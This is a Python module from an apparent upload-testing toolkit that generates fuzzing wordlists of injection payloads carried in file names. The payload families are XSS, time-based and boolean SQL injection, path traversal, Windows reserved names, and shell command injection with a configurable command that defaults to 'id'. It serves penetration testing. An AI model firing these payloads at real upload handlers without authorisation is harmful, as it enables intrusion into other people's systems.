"""Injections carried by the *file name* rather than the file body.

Many upload handlers reflect the uploaded name back into a page, pass it to a
shell (``mv``/``convert``), or store it in a query. The file content can be a
perfectly valid image and the bug still fires. These are fuzzing inputs: pairs
of (filename, what to watch for), shipped as wordlists for the sender/Intruder
plus a small valid image to attach them to.

Reference: CWE-434 / CWE-78 / CWE-79, and the "Other Upload Attacks" section of
the HTB File Upload Attacks module.
"""
from __future__ import annotations

from ..core import register, Context, Artifact

# A 1x1 GIF -- valid image content so only the *name* is under test.
TINY_GIF = (
    b"GIF89a\x01\x00\x01\x00\x80\x00\x00\x00\x00\x00\xff\xff\xff!"
    b"\xf9\x04\x01\x00\x00\x00\x00,\x00\x00\x00\x00\x01\x00\x01\x00\x00"
    b"\x02\x02D\x01\x00;"
)


def _lines(rows: list[tuple[str, str]]) -> str:
    """Render 'name  # what to watch for' so the list is usable by hand too."""
    width = max((len(n) for n, _ in rows), default=0)
    return "\n".join(f"{n.ljust(width)}  # {why}" for n, why in rows) + "\n"


def _names_only(rows: list[tuple[str, str]]) -> str:
    return "\n".join(n for n, _ in rows) + "\n"


# --------------------------------------------------------------------------- #
# Reflected-name injections (safe probes)
# --------------------------------------------------------------------------- #
def _xss_names() -> list[tuple[str, str]]:
    return [
        ('<script>alert(1)</script>.jpg', "name reflected unescaped in HTML"),
        ('"><img src=1 onerror=alert(1)>.jpg', "name reflected inside an attribute"),
        ("'><svg/onload=alert(1)>.jpg", "single-quoted attribute context"),
        ("javascript:alert(1).jpg", "name used as a link href"),
        ("<img src=x onerror=alert(1)>.png", "shorter variant for length limits"),
    ]


def _sqli_names() -> list[tuple[str, str]]:
    return [
        ("file'.jpg", "broken quote -> SQL error in the response"),
        ('file".jpg', "double-quote variant"),
        ("file';select pg_sleep(5)--.jpg", "time-based, PostgreSQL"),
        ("file';select sleep(5)#.jpg", "time-based, MySQL"),
        ("file' OR '1'='1.jpg", "boolean-based"),
    ]


def _traversal_names() -> list[tuple[str, str]]:
    return [
        ("../upload-arsenal.jpg", "one level up"),
        ("../../upload-arsenal.jpg", "two levels up"),
        ("../../../upload-arsenal.jpg", "three levels up"),
        ("..%2fupload-arsenal.jpg", "URL-encoded slash"),
        ("..%252fupload-arsenal.jpg", "double-encoded slash"),
        ("....//upload-arsenal.jpg", "survives a single strip of '../'"),
        ("..\\..\\upload-arsenal.jpg", "Windows separators"),
        ("/etc/upload-arsenal.jpg", "absolute path"),
    ]


def _windows_names() -> list[tuple[str, str]]:
    reserved = ["CON", "NUL", "PRN", "AUX", "COM1", "LPT1"]
    rows = [(f"{n}.jpg", f"Windows reserved device name ({n})") for n in reserved]
    rows += [
        ("file|whoami.jpg", "reserved char '|' -> error may disclose the path"),
        ("file<test>.jpg", "reserved chars '<' '>'"),
        ("file*.jpg", "wildcard char"),
        ("file?.jpg", "wildcard char"),
        ('file".jpg', "reserved quote char"),
        ("WEB~1.CON", "8.3 short-name collision"),
        ("UPLOA~1.JPG", "8.3 short name"),
        ("file .jpg", "trailing space, stripped by Windows"),
        ("file..jpg", "trailing dot, stripped by Windows"),
    ]
    return rows


def _error_names() -> list[tuple[str, str]]:
    return [
        ("A" * 300 + ".jpg", "overlong name -> error may disclose the upload dir"),
        ("" .join(chr(0x4e00 + i) for i in range(40)) + ".jpg", "multibyte name"),
        ("file%00.jpg", "encoded null byte"),
        ("file\n.jpg", "newline in the name"),
        (".jpg", "no basename"),
        ("..", "dot-dot as the whole name"),
    ]


@register("filename-injection", category="filename-injection", risk="safe",
          description="Filenames carrying XSS/SQLi/traversal/Windows payloads.",
          reference="CWE-79")
def filename_injection(ctx: Context):
    groups = {
        "xss": (_xss_names(), "Stored XSS if the name is reflected on a page."),
        "sqli": (_sqli_names(), "SQL injection if the name reaches a query."),
        "traversal": (_traversal_names(), "Writes outside the upload directory."),
        "windows": (_windows_names(), "Windows name handling and path disclosure."),
        "errors": (_error_names(), "Forces errors that disclose the upload path."),
    }
    for name, (rows, desc) in groups.items():
        yield Artifact(
            relpath=f"filename-injection/{name}.txt", data=_lines(rows),
            technique="filename-injection", category="filename-injection",
            risk="safe", description=desc,
            usage="Each line is a filename to send in the multipart filename= "
                  "field, with a valid image as the body. Comments after '#'.",
            reference="CWE-79",
        )
        yield Artifact(
            relpath=f"filename-injection/{name}.list", data=_names_only(rows),
            technique="filename-injection", category="filename-injection",
            risk="safe", description=f"{desc} (bare list for ffuf/Intruder).",
            usage="Load as the payload list for the filename= position.",
            reference="CWE-79",
        )

    yield Artifact(
        relpath="filename-injection/body.gif", data=TINY_GIF,
        technique="filename-injection", category="filename-injection",
        risk="safe",
        description="Valid 1x1 GIF to use as the body while fuzzing names.",
        usage="Attach as the file content so only the name is under test.",
        reference="CWE-434",
    )


# --------------------------------------------------------------------------- #
# Command injection through the name (active)
# --------------------------------------------------------------------------- #
@register("filename-command-injection", category="filename-injection",
          risk="active",
          description="Filenames that inject a shell command if the name hits a shell.",
          reference="CWE-78")
def filename_command_injection(ctx: Context):
    cmd = ctx.command or "id"
    rows = [
        (f"file$({cmd}).jpg", "command substitution"),
        (f"file`{cmd}`.jpg", "backtick substitution"),
        (f"file.jpg||{cmd}", "OR chain after a failing command"),
        (f"file.jpg;{cmd}", "semicolon chain"),
        (f"file.jpg&&{cmd}", "AND chain"),
        (f"file.jpg|{cmd}", "pipe"),
        (f"file$(IFS){cmd}.jpg", "IFS instead of a space"),
        (f"file%0a{cmd}%0a.jpg", "encoded newline"),
        (f"$({cmd}).jpg", "whole name is the substitution"),
    ]
    yield Artifact(
        relpath="filename-injection/command.txt", data=_lines(rows),
        technique="filename-command-injection", category="filename-injection",
        risk="active",
        description=f"Filenames injecting `{cmd}` if the name reaches a shell.",
        usage="Send as filename= with a valid image body. Pair with an OOB "
              "listener when the output is not reflected.",
        reference="CWE-78",
    )
    yield Artifact(
        relpath="filename-injection/command.list", data=_names_only(rows),
        technique="filename-command-injection", category="filename-injection",
        risk="active",
        description=f"Bare list of command-injection names running `{cmd}`.",
        usage="Load as the payload list for the filename= position.",
        reference="CWE-78",
    )
